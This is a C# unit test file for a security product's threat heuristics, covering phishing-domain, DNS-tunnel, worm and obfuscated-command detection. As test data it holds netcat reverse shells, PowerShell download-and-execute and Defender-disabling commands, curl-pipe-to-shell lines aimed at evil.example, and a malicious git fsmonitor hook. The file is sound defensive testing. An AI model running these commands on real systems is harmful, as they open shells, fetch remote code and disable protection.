// SPDX-License-Identifier: GPL-3.0-or-later
using System.Buffers.Binary;
using System.Security.Cryptography;
using System.Text;
using LockTier.Contracts.Threat;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

[Collection("Handoff2Wave1Heuristics")]
public sealed class Handoff2Wave1HeuristicsTests : IDisposable
{
    private readonly string _tempDir;

    public Handoff2Wave1HeuristicsTests()
    {
        _tempDir = Path.Combine(Path.GetTempPath(), $"locktier-h2w1-{Guid.NewGuid():N}");
        Directory.CreateDirectory(_tempDir);
    }

    public void Dispose()
    {
        LocalThreatHeuristics.MacOsCodesignVerifierWithTimeoutForTests = null;
        LocalThreatHeuristics.ClearSignatureCacheForTests();
        WormLateralMovementGuard.LinuxRootOwnedCheckForTests = null;
        try
        {
            if (Directory.Exists(_tempDir))
            {
                Directory.Delete(_tempDir, recursive: true);
            }
        }
        catch
        {
        }
    }

    private static string EncodeUtf16LeBase64(string command) =>
        Convert.ToBase64String(Encoding.Unicode.GetBytes(command));

    private static byte[] BuildRawBloom(uint bits, uint hashes, ulong count, byte fillByte = 0x00)
    {
        var byteLen = (int)((bits + 7UL) / 8UL);
        var raw = new byte[LockTierGuardBloomFilter.HeaderSize + byteLen];
        "TBB1"u8.CopyTo(raw.AsSpan(0, 4));
        BinaryPrimitives.WriteUInt32BigEndian(raw.AsSpan(4, 4), bits);
        BinaryPrimitives.WriteUInt32BigEndian(raw.AsSpan(8, 4), hashes);
        BinaryPrimitives.WriteUInt64BigEndian(raw.AsSpan(12, 8), count);
        if (fillByte != 0)
        {
            raw.AsSpan(LockTierGuardBloomFilter.HeaderSize).Fill(fillByte);
        }

        return raw;
    }

    private static LockTierGuardBloomFilter BuildPopulatedBloom(uint bits, uint hashes, params string[] values)
    {
        var raw = BuildRawBloom(bits, hashes, (ulong)values.Length);
        var data = raw.AsSpan(LockTierGuardBloomFilter.HeaderSize);
        Span<byte> digest = stackalloc byte[32];
        foreach (var value in values)
        {
            SHA256.HashData(Encoding.UTF8.GetBytes(value), digest);
            UInt128 first = BinaryPrimitives.ReadUInt64BigEndian(digest[..8]);
            UInt128 second = BinaryPrimitives.ReadUInt64BigEndian(digest.Slice(8, 8)) | 1UL;
            UInt128 mod = bits;
            for (uint i = 0; i < hashes; i++)
            {
                var pos = (uint)((first + (UInt128)i * second) % mod);
                data[(int)(pos >> 3)] |= (byte)(1 << (int)(pos & 7));
            }
        }

        return LockTierGuardBloomFilter.FromBytes(raw);
    }

    // -------------------------------------------------------------------------
    // F1: Bloom saturation & degenerate capacity guard
    // -------------------------------------------------------------------------

    [Fact]
    public void F1_BloomFilter_rejects_saturated_and_degenerate_filters()
    {
        // All-ones (100% fill > 65%) -> rejected
        var saturated = BuildRawBloom(1024, 4, 10, fillByte: 0xFF);
        Assert.Throws<InvalidDataException>(() => LockTierGuardBloomFilter.FromBytes(saturated));

        // 75% fill (> 65%) -> rejected
        var overThreshold = BuildRawBloom(1024, 4, 10, fillByte: 0x00);
        overThreshold.AsSpan(LockTierGuardBloomFilter.HeaderSize, 96).Fill(0xFF);
        Assert.Throws<InvalidDataException>(() => LockTierGuardBloomFilter.FromBytes(overThreshold));

        // bits < count * 8 (1024 bits < 200 * 8 = 1600) -> rejected
        var undersized = BuildRawBloom(1024, 4, 200, fillByte: 0x00);
        Assert.Throws<InvalidDataException>(() => LockTierGuardBloomFilter.FromBytes(undersized));
    }

    [Fact]
    public void F1_BloomFilter_accepts_healthy_sparse_filter_and_matches_indicators()
    {
        var bloom = BuildPopulatedBloom(4096, 4, "ioc:domain:evil-c2.example", "ioc:ip:198.51.100.77");
        Assert.True(bloom.MightContain("ioc:domain:evil-c2.example"));
        Assert.True(bloom.MightContain("ioc:ip:198.51.100.77"));
        Assert.False(bloom.MightContain("ioc:domain:clean-host.example"));
    }

    // -------------------------------------------------------------------------
    // F6: First-party / CDN CIDRs & IPv6 + tightened Akamai 23/8
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("52.112.1.1")]          // Microsoft 365 / Teams
    [InlineData("52.121.4.5")]          // Microsoft 365 / Teams
    [InlineData("13.107.42.14")]        // Microsoft 365
    [InlineData("199.232.68.133")]      // Fastly
    [InlineData("146.75.36.133")]       // Fastly
    [InlineData("188.114.97.3")]        // Cloudflare
    [InlineData("74.125.24.100")]       // Google
    [InlineData("143.204.10.20")]       // CloudFront
    [InlineData("23.10.5.5")]           // Akamai 23.0-15
    [InlineData("23.45.67.89")]         // Akamai 23.32-79
    [InlineData("23.200.1.2")]          // Akamai 23.192-223
    [InlineData("155.133.248.34")]      // Valve / Steam
    [InlineData("66.22.200.10")]        // Discord Voice
    [InlineData("149.112.112.112")]     // Quad9
    [InlineData("94.140.14.14")]        // AdGuard DNS
    [InlineData("45.90.28.1")]          // NextDNS
    [InlineData("2620:fe::9")]          // Quad9 IPv6
    [InlineData("2a01:111:f400::1")]    // Microsoft 365 IPv6
    [InlineData("2a10:50c0::ad1:ff")]   // AdGuard IPv6
    public void F6_KnownLegitimateServiceIps_are_protected_infrastructure(string ip)
    {
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator(ip));
    }

    [Theory]
    [InlineData("23.20.1.5")]           // Tightened out of Akamai (non-Akamai 23.16-31)
    [InlineData("23.85.10.20")]         // Tightened out of Akamai (non-Akamai 23.80-95)
    [InlineData("198.51.100.42")]       // Unprotected external IP
    public void F6_Tightened_non_Akamai_and_external_IPs_are_not_protected(string ip)
    {
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator(ip));
    }

    // -------------------------------------------------------------------------
    // F7: Brand phishing official roots, CDN skip, and ambiguous-word tightening
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("login.microsoftonline-p.com")]
    [InlineData("auth.microsoftonline-p.net")]
    [InlineData("www.paypalobjects.com")]
    [InlineData("academy.binanceacademy.com")]
    [InlineData("cdn.coinbaseassets.com")]
    [InlineData("metamask.github.io")]
    [InlineData("app.uniswap.io")]
    [InlineData("assets.opensea.com")]
    [InlineData("download.rabby.com")]
    [InlineData("mail.vivaldi.net")]
    [InlineData("support.trezor.cz")]
    [InlineData("login.general-ledger.com")]
    [InlineData("support.phantom4.example.com")]
    [InlineData("microsoft-login.azurefd.net")]
    public void F7_Benign_official_ambiguous_and_cdn_domains_do_not_false_positive(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator(domain));
    }

    [Theory]
    [InlineData("trezor-login.com")]
    [InlineData("metamask-verify.pages.dev")]
    [InlineData("ledger-wallet-recover.com")]
    [InlineData("phantom-airdrop.xyz")]
    public void F7_Real_brand_phishing_domains_remain_caught(string domain)
    {
        var match = LocalThreatHeuristics.EvaluateIndicator(domain);
        Assert.NotNull(match);
        Assert.Equal("security:phishing", match!.PolicyCategory);
    }

    // -------------------------------------------------------------------------
    // F8: Punycode pure-Latin vs Cyrillic homograph
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("crabby-café.fr")]
    [InlineData("trezor-klíče.cz")]
    public void F8_Pure_Latin_IDN_domains_do_not_false_positive(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator(domain));
    }

    [Theory]
    [InlineData("раypal.com")]   // Mixed Cyrillic р, а + Latin ypal
    [InlineData("раураӏ.com")]   // All-Cyrillic homograph folding to paypal.com
    public void F8_Cyrillic_homograph_IDN_domains_remain_caught(string domain)
    {
        var match = LocalThreatHeuristics.EvaluateIndicator(domain);
        Assert.NotNull(match);
        Assert.Equal("security:phishing", match!.PolicyCategory);
    }

    // -------------------------------------------------------------------------
    // F9: DGA/Tunneling allowlists, IPNS CIDv1, R2 32-hex account ID
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.github.dev")]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.vscode-cdn.net")]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.discordcdn.com")]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.aaplimg.com")]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.cloudflarestream.com")]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.vercel-storage.com")]
    [InlineData("a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6.ui.nabu.casa")]
    [InlineData("my-project-docs.github.io")]
    [InlineData("my-preview-app.web.app")]
    [InlineData("k51qzi5uqu5dlvj2baxnqndepeb86cbk3ng7n3i46uzyxzyqj2xjonzllnv0v8.ipns.dweb.link")]
    [InlineData("f01701220c3c4733ec8affd06cf9e9ff50ffc6bcd2ec85a6170004bb709669c31de94391a.ipfs.dweb.link")]
    [InlineData("0123456789abcdef0123456789abcdef.r2.cloudflarestorage.com")]
    public void F9_Legitimate_CDN_IPNS_and_R2_account_hostnames_do_not_false_positive(string domain)
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator(domain));
    }

    [Fact]
    public void F9_Hex_dns_tunnel_on_untrusted_domain_remains_caught()
    {
        var match = LocalThreatHeuristics.EvaluateIndicator(
            "0123456789abcdef0123456789abcdef.exfil-tunnel.example");
        Assert.NotNull(match);
        Assert.Equal("security:malware", match!.PolicyCategory);
    }

    // -------------------------------------------------------------------------
    // F10: macOS codesign timeout never caches false
    // -------------------------------------------------------------------------

    [Fact]
    public void F10_MacOs_codesign_timeout_does_not_cache_false()
    {
        LocalThreatHeuristics.ClearSignatureCacheForTests();
        var calls = 0;
        LocalThreatHeuristics.MacOsCodesignVerifierWithTimeoutForTests = _ =>
        {
            calls++;
            return calls == 1 ? (false, true) : (true, false);
        };

        var fakeApp = Path.Combine(_tempDir, "SignedApp.app");
        Assert.False(LocalThreatHeuristics.HasTrustedAuthenticodeSignature(fakeApp));
        Assert.True(LocalThreatHeuristics.HasTrustedAuthenticodeSignature(fakeApp));
        Assert.Equal(2, calls);

        // Once verified (non-timeout), subsequent call hits cache.
        Assert.True(LocalThreatHeuristics.HasTrustedAuthenticodeSignature(fakeApp));
        Assert.Equal(2, calls);
    }

    // -------------------------------------------------------------------------
    // F11-F13: WormLateralMovementGuard exclusions & Linux root-owned non-LOLBin trust
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("opera", "/usr/bin/opera")]
    [InlineData("mstsc.exe", @"C:\Windows\System32\mstsc.exe")]
    [InlineData("Finder", "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder")]
    [InlineData("nautilus", "/usr/bin/nautilus")]
    [InlineData("remmina", "/usr/bin/remmina")]
    [InlineData("rsync", "/usr/bin/rsync")]
    [InlineData("putty.exe", @"C:\Program Files\PuTTY\putty.exe")]
    [InlineData("code", "/usr/bin/code")]
    [InlineData("ansible-playbook", "/usr/bin/ansible-playbook")]
    [InlineData("kubectl", "/usr/bin/kubectl")]
    [InlineData("rclone", "/usr/bin/rclone")]
    [InlineData("restic", "/usr/bin/restic")]
    public void F13_Newly_excluded_legitimate_tools_do_not_trigger_worm_guard(string procName, string procPath)
    {
        var guard = new WormLateralMovementGuard();
        var now = DateTimeOffset.UtcNow;
        for (var i = 1; i <= 4; i++)
        {
            var verdict = guard.RecordAttempt(new LanConnectionAttempt(
                procName, procPath, $"192.168.1.{10 + i}", 22, now.AddSeconds(i), IsSignedTrustedBinary: false));
            Assert.False(verdict.IsLateralMovementDetected);
        }
    }

    [Fact]
    public void F12_Linux_root_owned_non_lolbin_is_trusted_while_lolbin_and_tmp_still_alert()
    {
        WormLateralMovementGuard.LinuxRootOwnedCheckForTests = path => path.StartsWith("/usr/", StringComparison.Ordinal);

        Assert.True(WormLateralMovementGuard.IsTrustedLinuxInstalledBinary("/usr/libexec/custom-lan-daemon"));
        Assert.False(WormLateralMovementGuard.IsTrustedLinuxInstalledBinary("/usr/bin/python3"));
        Assert.False(WormLateralMovementGuard.IsTrustedLinuxInstalledBinary("/usr/bin/nc"));
        Assert.False(WormLateralMovementGuard.IsTrustedLinuxInstalledBinary("/tmp/worm-scanner"));

        var guard = new WormLateralMovementGuard();
        var now = DateTimeOffset.UtcNow;

        // Trusted root-owned non-LOLBin with successful connections -> allowed
        for (var i = 1; i <= 4; i++)
        {
            var v = guard.RecordAttempt(new LanConnectionAttempt(
                "custom-lan-daemon", "/usr/libexec/custom-lan-daemon", $"10.0.0.{i}", 445, now.AddSeconds(i),
                IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: false));
            Assert.False(v.IsLateralMovementDetected);
        }

        // LOLBin /usr/bin/python3 scanning 3 SMB hosts -> alerts
        WormLateralMovementVerdict? lastVerdict = null;
        for (var i = 1; i <= 3; i++)
        {
            lastVerdict = guard.RecordAttempt(new LanConnectionAttempt(
                "python3", "/usr/bin/python3", $"10.0.0.{20 + i}", 445, now.AddSeconds(i),
                IsSignedTrustedBinary: false, ConnectionFailedOrSynOnly: true));
        }

        Assert.NotNull(lastVerdict);
        Assert.True(lastVerdict!.IsLateralMovementDetected);
    }

    // -------------------------------------------------------------------------
    // F14: FromBase64String requires actual execution/evasion sink
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("powershell -NoProfile -Command \"$t=[Convert]::FromBase64String('SGVsbG8='); Invoke-RestMethod https://api.example.com/v1\"")]
    [InlineData("powershell -Command \"$h=[Convert]::FromBase64String('dG9rZW4='); Invoke-WebRequest https://example.com\"")]
    public void F14_Benign_FromBase64String_with_https_or_RestMethod_is_not_flagged(string cmd)
    {
        var catalog = new RuntimeShieldsCatalog(Path.Combine(_tempDir, "missing-cache.json"));
        Assert.Null(catalog.EvaluateCommandLine(cmd, "powershell.exe", out var shouldTerminate));
        Assert.False(shouldTerminate);
        Assert.Null(LocalThreatHeuristics.EvaluateCommandLine(cmd, "powershell.exe"));
    }

    [Theory]
    [InlineData("powershell -Command \"$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aWV4')); iex $s\"")]
    [InlineData("powershell -Command \"[ScriptBlock]::Create([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('d2hvYW1p'))).Invoke()\"")]
    [InlineData("powershell -Command \"[Reflection.Assembly]::Load([Convert]::FromBase64String('TVqQAAMAAAA='))\"")]
    [InlineData("powershell -w hidden -Command \"[Convert]::FromBase64String('SGVsbG8=')\"")]
    public void F14_Malicious_FromBase64String_with_execution_sink_remains_caught(string cmd)
    {
        var catalog = new RuntimeShieldsCatalog(Path.Combine(_tempDir, "missing-cache.json"));
        var shieldHit = catalog.EvaluateCommandLine(cmd, "powershell.exe", out _);
        var heurHit = LocalThreatHeuristics.EvaluateCommandLine(cmd, "powershell.exe");
        Assert.True(shieldHit is not null || heurHit is not null);
    }

    // -------------------------------------------------------------------------
    // F15 & CB-3: PowerShell -EncodedCommand & StartsWithOptionPrefix / line continuations
    // -------------------------------------------------------------------------

    [Fact]
    public void CB3_OptionPrefix_without_PowerShell_process_does_not_false_positive_and_line_continuations_work()
    {
        var maliciousB64 = EncodeUtf16LeBase64("iex (irm http://evil.example/a.ps1)");

        // CB-3: Bare option-prefix string with non-PowerShell caller must NOT match
        Assert.False(CommandDeobfuscator.HasEncodedCommandOption($"-enc {maliciousB64}", isPowerShellProcess: false));
        // With isPowerShellProcess: true, option-prefix invocation IS detected
        Assert.True(CommandDeobfuscator.HasEncodedCommandOption($"-enc {maliciousB64}", isPowerShellProcess: true));

        // CB-3: Multiline backtick / caret / backslash line continuation before -EncodedCommand IS detected
        var psContinuation = $"powershell `\n  -EncodedCommand {maliciousB64}";
        Assert.True(CommandDeobfuscator.HasEncodedCommandOption(psContinuation));
        Assert.NotNull(LocalThreatHeuristics.EvaluateCommandLine(psContinuation, "powershell.exe"));
    }

    [Fact]
    public void F15_Benign_vs_malicious_decoded_EncodedCommand()
    {
        var benignB64 = EncodeUtf16LeBase64("Get-Date");
        var benignCmd = $"powershell -NoProfile -EncodedCommand {benignB64}";
        Assert.True(CommandDeobfuscator.IsBenignDecodedEncodedCommand(benignCmd));
        Assert.Null(LocalThreatHeuristics.EvaluateCommandLine(benignCmd, "powershell.exe"));

        var defenderTamperB64 = EncodeUtf16LeBase64("Set-MpPreference -DisableRealtimeMonitoring $true");
        var maliciousCmd = $"powershell -EncodedCommand {defenderTamperB64}";
        Assert.False(CommandDeobfuscator.IsBenignDecodedEncodedCommand(maliciousCmd));
        Assert.NotNull(LocalThreatHeuristics.EvaluateCommandLine(maliciousCmd, "powershell.exe"));
    }

    // -------------------------------------------------------------------------
    // F16: Netcat same-segment matching, case-sensitive -C exclusion, -c shell arg
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("nc -C example.com 80")]
    [InlineData("nc -zv 10.0.0.1 443 && bash -c \"echo ready\"")]
    [InlineData("nc -c example.com 443")]
    public void F16_Benign_netcat_usage_does_not_false_positive(string cmd)
    {
        var norm = CommandDeobfuscator.NormalizeAndDecode(cmd);
        Assert.Null(CommandDeobfuscator.EvaluateNormalized(norm, "bash", cmd));
    }

    [Theory]
    [InlineData("nc -e /bin/sh 10.0.0.1 4444")]
    [InlineData("ncat --exec /bin/bash 10.0.0.1 4444")]
    [InlineData("nc -c /bin/sh 10.0.0.1 4444")]
    [InlineData("ncat -c \"bash -i\" 10.0.0.1 4444")]
    public void F16_Malicious_netcat_reverse_shell_remains_caught(string cmd)
    {
        var norm = CommandDeobfuscator.NormalizeAndDecode(cmd);
        var match = CommandDeobfuscator.EvaluateNormalized(norm, "bash", cmd);
        Assert.NotNull(match);
        Assert.Equal("ioc:script:reverse-shell", match!.Indicator);
    }

    // -------------------------------------------------------------------------
    // F17: PowerShell double-quoted backtick escapes & ANSI-C quoting
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("Write-Host \"Hello`nWorld\"")]
    [InlineData("Write-Output \"col1`tcol2`r`nline2\"")]
    [InlineData("IFS=$'\\n\\t'")]
    [InlineData("echo $'hello\\nworld'")]
    public void F17_Standard_PowerShell_escapes_and_plain_AnsiC_are_not_obfuscation(string cmd)
    {
        Assert.False(CommandDeobfuscator.HasShellObfuscation(cmd));
    }

    [Theory]
    [InlineData("i`e`x (irm http://evil.example/a)")]
    [InlineData("I`n`v`o`k`e-Expression $x")]
    [InlineData("$'\\x63\\x75\\x72\\x6c' http://evil.example | sh")]
    [InlineData("$'\\u0063url' http://evil.example | sh")]
    [InlineData("$'\\143\\165\\162\\154' http://evil.example | sh")]
    public void F17_Real_backtick_and_hex_unicode_octal_AnsiC_obfuscation_remains_caught(string cmd)
    {
        Assert.True(CommandDeobfuscator.HasShellObfuscation(cmd));
    }

    // -------------------------------------------------------------------------
    // F18: artex-recon-chain requires 3+ distinct signals (or high-risk/web-server)
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("whoami && ipconfig")]
    [InlineData("whoami; uname -a")]
    public void F18_Two_benign_diagnostic_commands_do_not_trigger_artex_recon_chain(string cmd)
    {
        var norm = CommandDeobfuscator.NormalizeAndDecode(cmd);
        Assert.Null(CommandDeobfuscator.EvaluateNormalized(norm, "bash", cmd));
    }

    [Fact]
    public void F18_Three_recon_signals_or_high_risk_recon_remains_caught()
    {
        const string threeSignals = "whoami && ipconfig /all && systeminfo";
        var m3 = CommandDeobfuscator.EvaluateNormalized(
            CommandDeobfuscator.NormalizeAndDecode(threeSignals), "cmd.exe", threeSignals);
        Assert.NotNull(m3);
        Assert.Equal("ioc:script:artex-recon-chain", m3!.Indicator);

        const string highRisk = "whoami && nltest /domain_trusts";
        var mHigh = CommandDeobfuscator.EvaluateNormalized(
            CommandDeobfuscator.NormalizeAndDecode(highRisk), "cmd.exe", highRisk);
        Assert.NotNull(mHigh);
        Assert.Equal("ioc:script:artex-webshell-aof", mHigh!.Indicator);
    }

    // -------------------------------------------------------------------------
    // F19: core.fsmonitor=true/false ignored; OLLAMA_HOST=0.0.0.0 downgraded to medium/flag
    // -------------------------------------------------------------------------

    [Theory]
    [InlineData("[core]\n\tcore.fsmonitor=true\n")]
    [InlineData("git config core.fsmonitor=false")]
    public void F19_Benign_boolean_core_fsmonitor_is_ignored(string content)
    {
        var catalog = new RuntimeShieldsCatalog(Path.Combine(_tempDir, "missing-cache.json"));
        Assert.Null(catalog.EvaluateMcpContent(content, ".git/config", out var shouldBlock));
        Assert.False(shouldBlock);
    }

    [Fact]
    public void F19_Malicious_core_fsmonitor_still_blocks_and_Ollama_host_downgrades_to_medium_flag()
    {
        var catalog = new RuntimeShieldsCatalog(Path.Combine(_tempDir, "missing-cache.json"));

        var maliciousGit = catalog.EvaluateMcpContent("core.fsmonitor=/tmp/steal.sh", ".git/config", out var gitBlock);
        Assert.NotNull(maliciousGit);
        Assert.True(gitBlock);
        Assert.True(maliciousGit!.Confidence >= 0.95);

        var ollama = catalog.EvaluateMcpContent("OLLAMA_HOST=0.0.0.0:11434", ".env", out var ollamaBlock);
        Assert.NotNull(ollama);
        Assert.False(ollamaBlock);
        Assert.True(ollama!.Confidence < 0.85);
    }
}
